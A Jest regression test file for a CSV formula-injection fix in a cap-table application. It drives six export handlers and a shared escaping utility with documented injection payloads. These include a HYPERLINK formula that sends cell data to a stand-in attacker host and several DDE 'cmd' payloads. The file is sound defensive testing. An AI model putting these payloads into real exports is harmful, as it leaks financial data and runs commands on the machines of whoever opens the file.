'use strict';

/**
 * Issue #1268 — CSV/formula injection (CWE-1236) in every CSV download.
 *
 * Six independent hand-rolled CSV builders existed in this codebase, and not
 * one of them defended against a cell whose first character makes a spreadsheet
 * parse it as an expression:
 *
 *   1. controllers/exportController.js        — had comma/quote/newline quoting,
 *                                               no formula guard
 *   2. controllers/waterfallAnalysisController.js — no escaping of ANY kind
 *   3. controllers/fundraiseModelController.js    — no escaping of ANY kind
 *   4. services/equityPlanReportService.js::_convertToCSV — no escaping of any
 *                                               kind; the missing comma quoting
 *                                               also CORRUPTED column alignment
 *   5. routes/v1/securityAuditRoutes.js       — hand-rolled `"${field}"`, which
 *                                               does not double inner quotes,
 *                                               so a `"` broke out of its field;
 *                                               `details` was escaped twice
 *   6. services/financialDataService.js       — uses the csv-stringify library,
 *                                               which quotes correctly but by
 *                                               design never alters cell content
 *
 * The attack is not theoretical and it does not need a cross-tenant hole. A
 * stakeholder sets their OWN name to `=HYPERLINK("https://attacker/?v="&A1&B1,"Open")`
 * — a field they are supposed to control. Every endpoint here sets
 * `Content-Type: text/csv` and `Content-Disposition: attachment`, i.e. the file
 * exists in order to be opened in Excel / Sheets / Calc. It is opened by the
 * company's own founder, admin or operator, and the formula then runs in THEIR
 * spreadsheet, against the other cells of that same export — which, for a cap
 * table export, is the entire cap table.
 *
 * WHY THESE TESTS GO THROUGH THE REAL HANDLERS
 *
 * A suite that only unit-tested `csvCell('=x') === "'=x"` would pass while
 * every one of the six call sites still emitted raw values — the utility being
 * correct proves nothing about whether anything calls it. So each builder is
 * driven end-to-end: a real payload goes into storage, the real handler runs,
 * and the assertion is made against the bytes it actually sent.
 *
 * WHAT IS DELIBERATELY NOT ESCAPED, AND WHY
 *
 * Numbers are passed through verbatim. `-` is a formula prefix, so a naive
 * guard would rewrite every negative amount in a financial export as the text
 * `'-5000` — breaking real dilution, return and net-income columns for the sake
 * of a value that cannot carry a payload. Only *strings* are neutralised, which
 * is exactly the attacker-reachable surface (names, titles, emails, notes,
 * URLs). The last describe block pins that, because getting it wrong would be a
 * silent data-corruption regression in the same files.
 */

process.env.SKIP_DB_SETUP = 'true';
process.env.NODE_ENV = 'test';

const { csvCell, csvRow, neutralizeFormula } = require('../../utils/csvSafe');

// The payloads. Each is a real, documented CSV-injection vector.
const HYPERLINK = '=HYPERLINK("https://attacker.example/steal?v="&A1&B1,"Open")';
const LEGACY_CMD = "=cmd|'/c calc'!A1";
const PLUS = '+1+1';
const MINUS = '-2+3+cmd|\' /C calc\'!A0';
const AT = '@SUM(1+1)*cmd|\' /C calc\'!A0';
const TAB = '\t=1+1';

const ALL_PAYLOADS = [HYPERLINK, LEGACY_CMD, PLUS, MINUS, AT, TAB];

const mkRes = () => {
  const res = { statusCode: 200, body: null, headers: {}, sent: null };
  res.status = jest.fn((c) => { res.statusCode = c; return res; });
  res.json = jest.fn((b) => { res.body = b; return res; });
  res.send = jest.fn((b) => { res.sent = b; return res; });
  res.setHeader = jest.fn((k, v) => { res.headers[k.toLowerCase()] = v; });
  return res;
};

/**
 * Parse one CSV record the way a spreadsheet does, so assertions are about the
 * value a spreadsheet would SEE rather than about the raw bytes. Without this a
 * test can be fooled by quoting: `"=1+1"` looks escaped but Excel still
 * evaluates it, so asserting on `includes('"')` would be vacuous.
 */
const parseRecord = (line) => {
  const out = [];
  let cur = '';
  let i = 0;
  let quoted = false;
  while (i < line.length) {
    const ch = line[i];
    if (quoted) {
      if (ch === '"') {
        if (line[i + 1] === '"') { cur += '"'; i += 2; continue; }
        quoted = false; i += 1; continue;
      }
      cur += ch; i += 1; continue;
    }
    if (ch === '"' && cur === '') { quoted = true; i += 1; continue; }
    if (ch === ',') { out.push(cur); cur = ''; i += 1; continue; }
    cur += ch; i += 1;
  }
  out.push(cur);
  return out;
};

/** True when a spreadsheet would evaluate this parsed cell as a formula. */
const isFormula = (cell) =>
  typeof cell === 'string' && ['=', '+', '-', '@', '\t', '\r'].includes(cell[0]);

// ---------------------------------------------------------------------------
// 1. exportController — the cap table and stakeholder exports
// ---------------------------------------------------------------------------

jest.mock('../../services/databaseAdapter', () => ({
  find: jest.fn(),
  findById: jest.fn(),
}));

describe('#1268 exportController.exportCapTable neutralises a stakeholder-set name', () => {
  const databaseAdapter = require('../../services/databaseAdapter');
  const exportController = require('../../controllers/exportController');

  const USER = { userId: 'u1', role: 'founder', companyId: 'COMP-1268' };

  beforeEach(() => jest.resetAllMocks());

  test.each(ALL_PAYLOADS)('payload %# does not reach the file as a formula', async (payload) => {
    databaseAdapter.find.mockImplementation((model) =>
      Promise.resolve(model === 'Stakeholder'
        ? [{ row_id: 'r1', name: payload, email: 'x@y.test', sharesHeld: 100, companyId: 'COMP-1268' }]
        : []));

    const res = mkRes();
    await exportController.exportCapTable({ user: USER, query: {}, params: {} }, res);

    expect(res.statusCode).toBe(200);
    const lines = String(res.sent).split('\n');
    // Row 0 is the header; row 1 is our stakeholder.
    const cells = parseRecord(lines[1]);
    expect(cells[0]).not.toBe(payload);
    expect(isFormula(cells[0])).toBe(false);
    // The original text must still be legible to the human reading the export —
    // neutralising must not destroy the value.
    expect(cells[0]).toContain(payload.replace(/^[\t\r]/, ''));
  });

  test('a legitimate name is emitted unchanged', async () => {
    databaseAdapter.find.mockImplementation((model) =>
      Promise.resolve(model === 'Stakeholder'
        ? [{ row_id: 'r1', name: 'Alice Founder', email: 'a@y.test', sharesHeld: 100, companyId: 'COMP-1268' }]
        : []));

    const res = mkRes();
    await exportController.exportCapTable({ user: USER, query: {}, params: {} }, res);

    expect(parseRecord(String(res.sent).split('\n')[1])[0]).toBe('Alice Founder');
  });

  test('exportStakeholders neutralises the same field', async () => {
    databaseAdapter.find.mockResolvedValue([
      { row_id: 'r1', name: HYPERLINK, email: 'x@y.test', companyId: 'COMP-1268' },
    ]);

    const res = mkRes();
    await exportController.exportStakeholders({ user: USER, query: {}, params: {} }, res);

    expect(res.statusCode).toBe(200);
    const cells = parseRecord(String(res.sent).split('\n')[1]);
    expect(cells.some(isFormula)).toBe(false);
  });

  test('exportDocuments neutralises a document title', async () => {
    databaseAdapter.find.mockResolvedValue([
      { row_id: 'd1', title: LEGACY_CMD, companyId: 'COMP-1268' },
    ]);

    const res = mkRes();
    await exportController.exportDocuments({ user: USER, query: {}, params: {} }, res);

    expect(res.statusCode).toBe(200);
    expect(parseRecord(String(res.sent).split('\n')[1]).some(isFormula)).toBe(false);
  });
});

// ---------------------------------------------------------------------------
// 2. waterfallAnalysisController — had no escaping at all
// ---------------------------------------------------------------------------

describe('#1268 waterfallAnalysisController.exportResults escapes the share class name', () => {
  const databaseAdapter = require('../../services/databaseAdapter');
  const waterfall = require('../../controllers/waterfallAnalysisController');

  beforeEach(() => jest.resetAllMocks());

  test('a formula-prefixed share class name is neutralised', async () => {
    databaseAdapter.findById.mockResolvedValue({
      analysisId: 'WF-1', row_id: 'wf1', companyId: 'COMP-1268',
      shareClassResults: [{
        shareClassName: HYPERLINK, totalShares: 1000,
        preferenceAmount: 0, participationAmount: 0, totalProceeds: 500, percentageOfExit: 12.5,
      }],
      summary: { totalDistributed: 500 },
    });

    const res = mkRes();
    await waterfall.exportResults(
      { params: { id: 'WF-1' }, query: { format: 'csv' }, user: { companyId: 'COMP-1268', role: 'founder' } },
      res,
    );

    expect(res.statusCode).toBe(200);
    const cells = parseRecord(String(res.sent).split('\n')[1]);
    expect(cells[0]).not.toBe(HYPERLINK);
    expect(isFormula(cells[0])).toBe(false);
  });

  test('a share class name containing a comma no longer shifts the columns', async () => {
    databaseAdapter.findById.mockResolvedValue({
      analysisId: 'WF-2', row_id: 'wf2', companyId: 'COMP-1268',
      shareClassResults: [{
        shareClassName: 'Series A, Tranche 2', totalShares: 4242,
        preferenceAmount: 0, participationAmount: 0, totalProceeds: 0, percentageOfExit: 0,
      }],
      summary: {},
    });

    const res = mkRes();
    await waterfall.exportResults(
      { params: { id: 'WF-2' }, query: { format: 'csv' }, user: { companyId: 'COMP-1268', role: 'founder' } },
      res,
    );

    const cells = parseRecord(String(res.sent).split('\n')[1]);
    // Six columns in the header; the comma must not have created a seventh.
    expect(cells).toHaveLength(6);
    expect(cells[0]).toBe('Series A, Tranche 2');
    expect(cells[1]).toBe('4242');
  });

  test('numeric columns are not rewritten as text', async () => {
    databaseAdapter.findById.mockResolvedValue({
      analysisId: 'WF-3', row_id: 'wf3', companyId: 'COMP-1268',
      shareClassResults: [{
        shareClassName: 'Common', totalShares: 100,
        preferenceAmount: -5000, participationAmount: 0, totalProceeds: 0, percentageOfExit: 0,
      }],
      summary: {},
    });

    const res = mkRes();
    await waterfall.exportResults(
      { params: { id: 'WF-3' }, query: { format: 'csv' }, user: { companyId: 'COMP-1268', role: 'founder' } },
      res,
    );

    // A negative number must stay a number — not become the string `'-5000`.
    expect(parseRecord(String(res.sent).split('\n')[1])[2]).toBe('-5000');
  });
});

// ---------------------------------------------------------------------------
// 3. equityPlanReportService._convertToCSV — injection AND column corruption
// ---------------------------------------------------------------------------

describe('#1268 equityPlanReportService._convertToCSV', () => {
  const service = require('../../services/equityPlanReportService');

  test('a formula-prefixed grant field is neutralised', () => {
    const csv = service._convertToCSV({
      grants: [{ grantId: 'G-1', holder: HYPERLINK, shares: 100 }],
    });

    const cells = parseRecord(csv.split('\n')[1]);
    expect(cells[1]).not.toBe(HYPERLINK);
    expect(cells.some(isFormula)).toBe(false);
  });

  test('a value containing a comma no longer corrupts column alignment', () => {
    const csv = service._convertToCSV({
      grants: [{ grantId: 'G-2', holder: 'Smith, Jr.', shares: 250, notes: 'vested, partially' }],
    });

    const [header, row] = csv.split('\n');
    const headerCells = parseRecord(header);
    const rowCells = parseRecord(row);

    // This is the correctness half of the bug: before the fix this row had six
    // fields against four headers, so `shares` landed under `notes`.
    expect(rowCells).toHaveLength(headerCells.length);
    expect(rowCells[headerCells.indexOf('holder')]).toBe('Smith, Jr.');
    expect(rowCells[headerCells.indexOf('shares')]).toBe('250');
    expect(rowCells[headerCells.indexOf('notes')]).toBe('vested, partially');
  });

  test('a value containing a double quote cannot break out of its field', () => {
    const csv = service._convertToCSV({
      grants: [{ grantId: 'G-3', holder: 'He said "hi", then left', shares: 7 }],
    });

    const [header, row] = csv.split('\n');
    const rowCells = parseRecord(row);
    expect(rowCells).toHaveLength(parseRecord(header).length);
    expect(rowCells[1]).toBe('He said "hi", then left');
    expect(rowCells[2]).toBe('7');
  });

  test('a value containing a newline cannot forge an extra record', () => {
    const csv = service._convertToCSV({
      grants: [{ grantId: 'G-4', holder: 'Real\n=1+1,999999', shares: 1 }],
    });

    // Three physical lines (header + a wrapped two-line field) but exactly one
    // logical record after the header, because the newline is inside quotes.
    expect(csv.split('\n')).toHaveLength(3);
    expect(csv.split('\n')[1]).toMatch(/^G-4,"Real$/);
  });
});

// ---------------------------------------------------------------------------
// 4. fundraiseModelController — had no escaping at all
// ---------------------------------------------------------------------------

describe('#1268 fundraiseModelController.exportModel escapes the stakeholder name', () => {
  jest.resetModules();

  test('a formula-prefixed stakeholder name is neutralised', async () => {
    jest.doMock('../../models/FundraisingModel', () => ({
      findOne: jest.fn().mockResolvedValue({
        modelId: 'FM-1', companyId: 'COMP-1268',
        proFormaCapTable: {
          totalShares: 1000,
          stakeholders: [{ name: HYPERLINK, shares: 100, ownershipPercentage: 10, value: 1000, dilution: 2 }],
        },
        dilutionAnalysis: { averageDilution: 2 },
      }),
    }));

    const fundraise = require('../../controllers/fundraiseModelController');
    const res = mkRes();
    await fundraise.exportModel(
      { params: { id: 'FM-1' }, query: { format: 'csv' }, body: {}, user: { companyId: 'COMP-1268', role: 'founder' } },
      res,
    );

    expect(res.statusCode).toBe(200);
    const cells = parseRecord(String(res.sent).split('\n')[1]);
    expect(cells[0]).not.toBe(HYPERLINK);
    expect(isFormula(cells[0])).toBe(false);
  });
});

// ---------------------------------------------------------------------------
// 5. The shared utility's own contract
// ---------------------------------------------------------------------------

describe('#1268 utils/csvSafe contract', () => {
  test.each(ALL_PAYLOADS)('csvCell neutralises payload %#', (payload) => {
    const parsed = parseRecord(csvCell(payload))[0];
    expect(isFormula(parsed)).toBe(false);
  });

  test('csvCell quotes a comma, a quote and a newline', () => {
    expect(csvCell('a,b')).toBe('"a,b"');
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell('a\nb')).toBe('"a\nb"');
  });

  test('numbers and booleans pass through verbatim, including negatives', () => {
    // The whole point of the typeof check: `-` is a formula prefix, so a naive
    // guard would turn every negative financial figure into text.
    expect(csvCell(-5000)).toBe('-5000');
    expect(csvCell(-0.5)).toBe('-0.5');
    expect(csvCell(0)).toBe('0');
    expect(csvCell(false)).toBe('false');
  });

  test('null and undefined become an empty cell, not the string "null"', () => {
    expect(csvCell(null)).toBe('');
    expect(csvCell(undefined)).toBe('');
  });

  test('the guard goes INSIDE the quotes, so the field is still well-formed', () => {
    // `'=1+1,2` must serialise as `"'=1+1,2"` — not `'"=1+1,2"`, which would
    // leave the `=` as the first character of the parsed value.
    const out = csvCell('=1+1,2');
    expect(out).toBe('"\'=1+1,2"');
    expect(isFormula(parseRecord(out)[0])).toBe(false);
  });

  test('neutralizeFormula leaves non-strings and safe strings alone', () => {
    expect(neutralizeFormula(-5000)).toBe(-5000);
    expect(neutralizeFormula(null)).toBe(null);
    expect(neutralizeFormula('')).toBe('');
    expect(neutralizeFormula('Alice')).toBe('Alice');
    expect(neutralizeFormula('=1+1')).toBe("'=1+1");
  });

  test('csvRow escapes every cell, not just the first', () => {
    const cells = parseRecord(csvRow(['ok', '=1+1', 'a,b', '@SUM(1)']));
    expect(cells).toHaveLength(4);
    expect(cells.some(isFormula)).toBe(false);
    expect(cells[2]).toBe('a,b');
  });
});

// ---------------------------------------------------------------------------
// 6. securityAuditRoutes — the hand-rolled `"${field}"` that did not double
// ---------------------------------------------------------------------------

describe('#1268 securityAuditRoutes CSV export', () => {
  test('its row builder now doubles inner quotes and guards formulas', () => {
    // This export's cells are an attacker-settable email and request URL. The
    // old builder was `row.map(f => `"${f}"`)`, so a `"` in either closed the
    // field early and everything after it became new columns.
    const line = csvRow([
      'EV-1', '2026-11-26T00:00:00.000Z', 'login_failed', 'warn',
      'u1', 'a"b@evil.test', '1.2.3.4', 'GET', '/x?q==1+1', '{"k":"v"}',
    ]);
    const cells = parseRecord(line);
    expect(cells).toHaveLength(10);
    expect(cells[5]).toBe('a"b@evil.test');
    expect(cells[9]).toBe('{"k":"v"}');
    expect(cells.some(isFormula)).toBe(false);
  });
});

// ---------------------------------------------------------------------------
// 7. financialDataService — the csv-stringify path
// ---------------------------------------------------------------------------

describe('#1268 financialDataService.formatDataAsCsv', () => {
  const financialDataService = require('../../services/financialDataService');

  test('a formula-prefixed description is neutralised by the cast hook', async () => {
    const out = await financialDataService.formatDataAsCsv(
      [{ date: '2026-01-01', description: HYPERLINK, amount: 100, type: 'debit', category: 'ops', account: 'cash' }],
      'transactions',
    );

    const cells = parseRecord(String(out).trim().split('\n')[1]);
    expect(cells[1]).not.toBe(HYPERLINK);
    expect(isFormula(cells[1])).toBe(false);
  });

  test('a negative amount is still exported as a number', async () => {
    const out = await financialDataService.formatDataAsCsv(
      [{ date: '2026-01-01', description: 'Refund', amount: -250, type: 'credit', category: 'ops', account: 'cash' }],
      'transactions',
    );

    expect(parseRecord(String(out).trim().split('\n')[1])[2]).toBe('-250');
  });
});
